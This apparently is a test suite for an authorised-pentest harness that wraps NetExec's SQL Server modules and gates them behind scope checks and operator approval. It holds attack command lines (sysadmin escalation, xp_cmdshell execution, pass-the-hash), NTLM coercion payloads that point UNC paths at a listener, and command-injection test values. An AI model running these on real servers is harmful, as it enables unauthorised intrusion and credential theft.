"""SQL Server operations (mssql): the argument vectors are the ones NetExec documents (its modules
and options, checked by the tool-usage manifest), the parsers read the modules' own lines, a read
keeps metadata only, a command's output is the target's text (artifact and a sample, never the
evidence log), a write that stays says so on the plan, and the login reaches the runner and nothing
else."""

from __future__ import annotations

from pathlib import Path

from turboharness.api import app as _app  # noqa: F401
from turboharness.policy.scope import ActionClass
from turboharness.tools import mssql

from conftest import FakeRunner
from test_api import PASSPHRASE, call, client, mcp_session, sign_in
from test_mission import settle

LOGIN = "LowPriv-P@ss!"


def _h(c):
    return {"X-Operator-Token": c.token}


def _login(c) -> str:
    return c.post("/api/loot", json={"kind": "password", "value": LOGIN, "account": "sql_svc",
                                     "realm": "corp.example"}, headers=_h(c)).json()["id"]


def _run(c, operation, **extra) -> dict:
    made = c.post("/api/mssql", json={"operation": operation, "host": "10.213.77.10", "username": "sql_svc",
                                      "credential_id": _login(c), "domain": "corp.example", **extra},
                  headers=_h(c))
    assert made.status_code == 200, made.text
    plan = made.json()
    c.post(f"/api/plans/{plan['id']}/approve", headers=_h(c))
    settle(c, plan["id"])
    return c.get(f"/api/plans/{plan['id']}").json()


def test_the_vectors_are_netexecs():
    r = mssql.MssqlRequest(operation=mssql.Operation.priv, host="10.0.0.5", username="sql_svc",
                           domain="sevenkingdoms.local", password="P@ss")
    assert mssql.render_command(r) == ("nxc mssql 10.0.0.5 -u sql_svc --port 1433 -d sevenkingdoms.local "
                                       "-p ******** -M mssql_priv")
    assert mssql.render_command(r.model_copy(update={"operation": mssql.Operation.links})).endswith("-M enum_links")
    assert mssql.render_command(r.model_copy(update={"operation": mssql.Operation.privesc})).endswith(
        "-M mssql_priv -o ACTION=privesc")
    assert mssql.render_command(r.model_copy(update={"operation": mssql.Operation.rollback})).endswith(
        "-M mssql_priv -o ACTION=rollback")
    assert mssql.render_command(r.model_copy(update={"operation": mssql.Operation.enable_cmdshell})).endswith(
        "-M enable_cmdshell -o ACTION=enable")
    assert mssql.render_command(r.model_copy(update={"operation": mssql.Operation.link_disable_cmdshell,
                                                     "linked_server": "NORTH"})).endswith(
        "-M link_enable_cmdshell -o LINKED_SERVER=NORTH ACTION=disable")
    assert mssql.render_command(r.model_copy(update={"operation": mssql.Operation.link_exec,
                                                     "linked_server": "NORTH", "command": "whoami"})).endswith(
        "-M link_xpcmd -o LINKED_SERVER=NORTH CMD=whoami")
    assert mssql.render_command(r.model_copy(update={"operation": mssql.Operation.exec,
                                                     "command": "whoami /all"})).endswith("-x whoami /all")
    # the coercion: the listener is a validated IP, so the option value passes the structural guard
    assert mssql.render_command(r.model_copy(update={"operation": mssql.Operation.coerce,
                                                     "listener_ip": "10.10.10.5"})).endswith(
        "-M mssql_coerce -o LISTENER=10.10.10.5")
    assert r.model_copy(update={"operation": mssql.Operation.coerce,
                                "listener_ip": "10.10.10.5"}).action_class() is ActionClass.intrusive
    assert mssql.Operation.coerce not in mssql.READS
    assert mssql.OPEN_METHODS == ("xp_dirtree", "xp_fileexist")
    local = r.model_copy(update={"domain": None, "local_auth": True, "port": 1434, "nt_hash": "a" * 32, "password": None})
    assert mssql.build_argv(local, mask=True)[3:9] == ["-u", "sql_svc", "--port", "1434", "--local-auth", "-H"]
    assert mssql.build_argv(local)[9] == f"aad3b435b51404eeaad3b435b51404ee:{'a' * 32}"
    for op in mssql.Operation:
        cls = r.model_copy(update={"operation": op, "linked_server": "NORTH" if op in mssql.LINKED else None,
                                   "command": "whoami" if op in mssql.RUNS else None}).action_class()
        assert cls is (ActionClass.auth_traverse if op in mssql.READS else ActionClass.intrusive), op


def test_what_the_request_refuses():
    base = dict(host="10.0.0.5", username="sql_svc", domain="corp.example", password="P@ss")
    import pytest
    for bad in ({"operation": "exec", "command": "whoami`calc`"}, {"operation": "exec", "command": "whoami\nnet user"},
                {"operation": "exec"}, {"operation": "link_exec", "linked_server": "NORTH"},
                {"operation": "links", "linked_server": "NORTH"}, {"operation": "links", "command": "whoami"},
                {"operation": "links", "local_auth": True}, {"operation": "links", "host": "sql01.corp.example"},
                {"operation": "links", "port": 70000}, {"operation": "links", "domain": "corp", "local_auth": True},
                {"operation": "coerce"}, {"operation": "coerce", "listener_ip": "listener.corp.example"},
                {"operation": "coerce", "listener_ip": "10.10.10.5/24"}, {"operation": "links", "listener_ip": "10.10.10.5"},
                {"operation": "coerce", "listener_ip": "10.10.10.5", "command": "whoami"}):
        with pytest.raises(ValueError):
            mssql.MssqlRequest(**{**base, **bad})
    with pytest.raises(ValueError):   # exactly one secret
        mssql.MssqlRequest(**base, operation="links", aes_key="a" * 32)


def test_the_parsers_read_the_modules_own_lines():
    assert mssql.parse_logins(
        "MSSQL 10.0.0.5 1433 BRAAVOS Enumerated logins\n"
        "MSSQL 10.0.0.5 1433 BRAAVOS Login Name       Type       Status\n"
        "MSSQL 10.0.0.5 1433 BRAAVOS ----------       ----       ------\n"
        "MSSQL 10.0.0.5 1433 BRAAVOS sa               SQL        Disabled\n"
        "MSSQL 10.0.0.5 1433 BRAAVOS CORP\\sql_svc     Domain     Enabled\n"
        "MSSQL 10.0.0.5 1433 BRAAVOS [*] something else\n") == {
        "logins": [{"name": "sa", "type": "SQL", "status": "Disabled"},
                   {"name": "CORP\\sql_svc", "type": "Domain", "status": "Enabled"}], "count": 2, "error": None}
    assert mssql.parse_logins("MSSQL 10.0.0.5 1433 B No logins found.")["error"] is None
    assert mssql.parse_logins("MSSQL 10.0.0.5 1433 B [*] Windows local auth\n")["error"] == ""
    links = mssql.parse_links("MSSQL 10.0.0.5 1433 B Linked servers found:\nMSSQL 10.0.0.5 1433 B Linked server: NORTH\n"
                              "MSSQL 10.0.0.5 1433 B   - Local login: sql_svc\nMSSQL 10.0.0.5 1433 B   - Remote login: north\\sql_svc\n")
    assert links == {"links": [{"server": "NORTH", "local_login": "sql_svc", "remote_login": "north\\sql_svc"}],
                     "count": 1, "error": None}
    assert mssql.parse_links("MSSQL 10.0.0.5 1433 B No linked servers found.")["count"] == 0
    assert mssql.parse_links("MSSQL 10.0.0.5 1433 B Linked servers found:\nMSSQL 10.0.0.5 1433 B   - NORTH\n")["links"] == [
        {"server": "NORTH", "local_login": "", "remote_login": ""}]
    priv = mssql.parse_priv("MSSQL 10.0.0.5 1433 B sql_svc can privesc via dbowner\n"
                            "MSSQL 10.0.0.5 1433 B sql_svc can impersonate: sa (sysadmin)\n"
                            "MSSQL 10.0.0.5 1433 B bob can impersonate: sa\n"
                            "MSSQL 10.0.0.5 1433 B mary can impersonate: dba (which can privesc via dbowner)\n",
                            mssql.Operation.priv)
    assert priv == {"sysadmin": False, "db_owner": True, "changed": False, "error": None, "impersonations": [
        {"who": "sql_svc", "grantor": "sa", "grantor_is": "sysadmin"},
        {"who": "bob", "grantor": "sa", "grantor_is": ""},
        {"who": "mary", "grantor": "dba", "grantor_is": "dbowner"}]}
    assert mssql.parse_priv("MSSQL 10.0.0.5 1433 B sql_svc is already a sysadmin\n", mssql.Operation.priv)["sysadmin"]
    assert mssql.parse_priv("MSSQL 10.0.0.5 1433 B sql_svc is now a sysadmin! (Pwn3d!)\n",
                            mssql.Operation.privesc)["changed"]
    refused = mssql.parse_priv("MSSQL 10.0.0.5 1433 B [-] MSSQL 10.0.0.5:1433 (sql01): sql_svc: invalid credential\n",
                               mssql.Operation.priv)
    assert refused["sysadmin"] is False and refused["error"] == (
        "MSSQL 10.0.0.5:1433 (sql01): sql_svc: invalid credential")   # said, not hidden
    assert mssql.parse_priv("MSSQL 10.0.0.5 1433 B can't find any path to privesc\n",
                            mssql.Operation.privesc)["error"] == "can't find any path to privesc"
    assert mssql.parse_priv("MSSQL 10.0.0.5 1433 B sysadmin role removed\n", mssql.Operation.rollback)["changed"]
    assert mssql.parse_cmdshell("MSSQL 10.0.0.5 1433 B xp_cmdshell successfully enabled.\n") == {
        "changed": True, "state": "enabled", "server": "", "error": None}
    assert mssql.parse_cmdshell("MSSQL 10.0.0.5 1433 B xp_cmdshell disabled on NORTH\n")["server"] == "NORTH"
    assert mssql.parse_cmdshell("MSSQL 10.0.0.5 1433 B Failed to enable xp_cmdshell: denied\n")["error"]
    ran = mssql.parse_exec("MSSQL 10.0.0.5 1433 B Executed command via mssqlexec\nMSSQL 10.0.0.5 1433 B nt authority\\network service\n")
    assert ran == {"ran": True, "output": "nt authority\\network service", "error": None}
    assert mssql.parse_exec("MSSQL 10.0.0.5 1433 B Command executed but returned no output\n")["ran"] is True
    assert mssql.parse_exec("MSSQL 10.0.0.5 1433 B Execute command failed, error: denied\n") == {
        "ran": False, "output": "", "error": "Execute command failed, error: denied"}
    # mssql_coerce: one line per statement the server refused, then the line that says it is done
    coerce = mssql.parse_mssql(
        mssql.MssqlRequest(operation="coerce", host="10.0.0.5", username="sql_svc", domain="corp.example",
                           password="P@ss", listener_ip="10.10.10.5"),
        r"MSSQL 10.0.0.5 1433 CORP\sql_svc [-] Failed to execute command: BACKUP LOG [TESTING] TO DISK = '\\10.10.10.5\file';, Error: The BACKUP LOG is not allowed on this database." + "\n"
        r"MSSQL 10.0.0.5 1433 CORP\sql_svc [-] Failed to execute command: CREATE TABLE #TEXTFILE (column1 NVARCHAR(100)); BULK INSERT #TEXTFILE FROM '\\10.10.10.5\file'; DROP TABLE #TEXTFILE;, Error: denied" + "\n"
        r"MSSQL 10.0.0.5 1433 CORP\sql_svc [-] Failed to execute command: xp_dirtree '\\10.10.10.5\file';, Error: refused" + "\n"
        "MSSQL 10.0.0.5 1433 CORP\\sql_svc [*] Commands executed successfully, check the listener for results\n")
    assert coerce == {"operation": "coerce", "sent": True, "listener": "10.10.10.5", "failed": 3,
                      "failed_methods": ["BACKUP LOG", "CREATE TABLE", "xp_dirtree"], "error": None}
    assert mssql.parse_coerce("MSSQL 10.0.0.5 1433 B [-] LISTENER option is required!\n") == {
        "sent": False, "listener": "", "failed": 0, "failed_methods": [], "error": "LISTENER option is required!"}


def _answer(operation: str) -> str:
    return {
        "links": "MSSQL 10.213.77.10 1433 SQL01 Linked servers found:\nMSSQL 10.213.77.10 1433 SQL01 Linked server: NORTH\n"
                 "MSSQL 10.213.77.10 1433 SQL01   - Local login: sql_svc\nMSSQL 10.213.77.10 1433 SQL01   - Remote login: north\\sql_svc\n",
        "priv": "MSSQL 10.213.77.10 1433 SQL01 sql_svc can privesc via dbowner\n",
        "privesc": "MSSQL 10.213.77.10 1433 SQL01 sql_svc is now a sysadmin! (Pwn3d!)\n",
        "enable_cmdshell": "MSSQL 10.213.77.10 1433 SQL01 xp_cmdshell successfully enabled.\n",
        "exec": "MSSQL 10.213.77.10 1433 SQL01 Executed command via mssqlexec\nMSSQL 10.213.77.10 1433 SQL01 nt authority\\network service\n",
        "link_exec": "MSSQL 10.213.77.10 1433 SQL01 Executed command via linked server\nMSSQL 10.213.77.10 1433 SQL01 NORTH\\svc\n",
        "coerce": r"MSSQL 10.213.77.10 1433 SQL01 [-] Failed to execute command: BACKUP DATABASE [TESTING] TO DISK = '\\10.213.77.250\file';, Error: denied" + "\n"
                  "MSSQL 10.213.77.10 1433 SQL01 [*] Commands executed successfully, check the listener for results\n",
    }[operation]


def test_through_the_stack(settings, runner):
    async def answer(request):
        seen.append(request)
        return mssql.parse_mssql(request, _answer(request.operation.value))
    runner.run_mssql = answer
    c = client(settings, runner)
    sign_in(c)
    c.harness.loot.unlock(PASSPHRASE)
    seen: list = []

    links = _run(c, "links")
    assert links["status"] == "done" and links["action_class"] == "auth_traverse", links.get("note")
    assert links["steps"][0]["result"] == {"operation": "links", "links": [
        {"server": "NORTH", "local_login": "sql_svc", "remote_login": "north\\sql_svc"}], "count": 1, "error": None}
    assert "KEPT" not in (links.get("note") or "") and "Changed" not in (links.get("note") or "")

    esc = _run(c, "privesc")
    assert esc["status"] == "done" and esc["action_class"] == "intrusive"
    assert esc["steps"][0]["result"]["changed"] and esc["steps"][0]["result"]["left_so"]
    assert "was made a sysadmin of 10.213.77.10" in esc["note"] and "operation rollback" in esc["note"]

    shell = _run(c, "exec", command="whoami")
    assert shell["status"] == "done" and shell["steps"][0]["result"]["output"] == "nt authority\\network service"
    assert shell["steps"][0]["command"].endswith("-x whoami")
    art = list(Path(c.harness.dir).rglob("mssql.txt"))
    assert any("nt authority\\network service" in p.read_text(encoding="utf-8") for p in art)
    evidence = (c.harness.dir / "evidence.jsonl").read_text(encoding="utf-8")
    import re as _re
    assert "network service" not in evidence            # the evidence log: the length of the output, never the text
    assert _re.search(r'"output_bytes": %d' % len("nt authority\\network service"), evidence)
    assert LOGIN not in evidence + (c.harness.dir / "state.json").read_text(encoding="utf-8") + str(shell)
    (req,) = seen[-1:]
    assert req.password == LOGIN and req.command == "whoami"

    linked = _run(c, "link_exec", linked_server="NORTH", command="whoami")
    assert linked["steps"][0]["result"]["output"] == "NORTH\\svc"
    assert linked["steps"][0]["command"].endswith("-M link_xpcmd -o LINKED_SERVER=NORTH CMD=whoami")

    # the coercion: intrusive, the listener a second address of the plan, nothing in the result but
    # the module's own words
    coerced = _run(c, "coerce", listener_ip="10.213.77.250")
    assert coerced["status"] == "done" and coerced["action_class"] == "intrusive", coerced.get("note")
    assert coerced["steps"][0]["result"] == {
        "operation": "coerce", "sent": True, "listener": "10.213.77.250", "failed": 1,
        "failed_methods": ["BACKUP DATABASE"], "error": None}
    assert coerced["steps"][0]["command"].endswith("-M mssql_coerce -o LISTENER=10.213.77.250")
    assert "10.213.77.250/32" in coerced["targets"] and len(coerced["scope"]) == 2
    (req,) = seen[-1:]
    assert req.listener_ip == "10.213.77.250" and req.command is None


def test_a_refusal_is_a_failed_plan_and_the_scope_gates_the_host(settings, runner):
    from turboharness.runner_client import RunnerError

    async def refused(request):
        # what the real runner does with a result that carries an error: the job fails
        raise RunnerError("mssql failed (exit 0): [-] invalid credential")
    runner.run_mssql = refused
    seen: list = []
    c = client(settings, runner)
    sign_in(c)
    body = {"operation": "priv", "host": "10.213.77.10", "username": "sql_svc", "credential_id": _login(c),
            "domain": "corp.example"}
    plan = c.post("/api/mssql", json=body, headers=_h(c)).json()
    c.post(f"/api/plans/{plan['id']}/approve", headers=_h(c))
    settle(c, plan["id"])
    done = c.get(f"/api/plans/{plan['id']}").json()
    assert done["status"] == "failed"
    # the host is the policy target: the scope partitions it like any other plan's
    outside = c.post("/api/mssql", json={**body, "host": "192.0.2.9"}, headers=_h(c)).json()
    assert outside["status"] in ("blocked", "pending_approval") and "scope" in outside
    # a listener outside the scope blocks the coercion, as the standalone coercion's does
    toward_outside = c.post("/api/mssql", json={**body, "operation": "coerce", "listener_ip": "192.0.2.9"},
                            headers=_h(c)).json()
    assert toward_outside["status"] == "blocked" and "listener 192.0.2.9" in toward_outside["note"]
    assert c.post("/api/mssql", json={**body, "operation": "xp_cmdshell"}, headers=_h(c)).status_code == 422
    assert seen == []


def test_the_assistant_can_ask(settings, runner):
    with client(settings, runner) as c:
        sign_in(c)
        c.harness.loot.unlock(PASSPHRASE)
        asked = call(c, mcp_session(c), "mssql", {"operation": "priv", "host": "10.213.77.10",
                                                  "username": "sql_svc", "domain": "corp.example",
                                                  "credential_id": _login(c)})
        assert asked["plan_id"] and asked["status"] == "pending_approval", asked
        bad = call(c, mcp_session(c), "mssql", {"operation": "links", "host": "10.213.77.10",
                                                "username": "sql_svc", "credential_id": "nope"})
        assert "error" in bad and FakeRunner
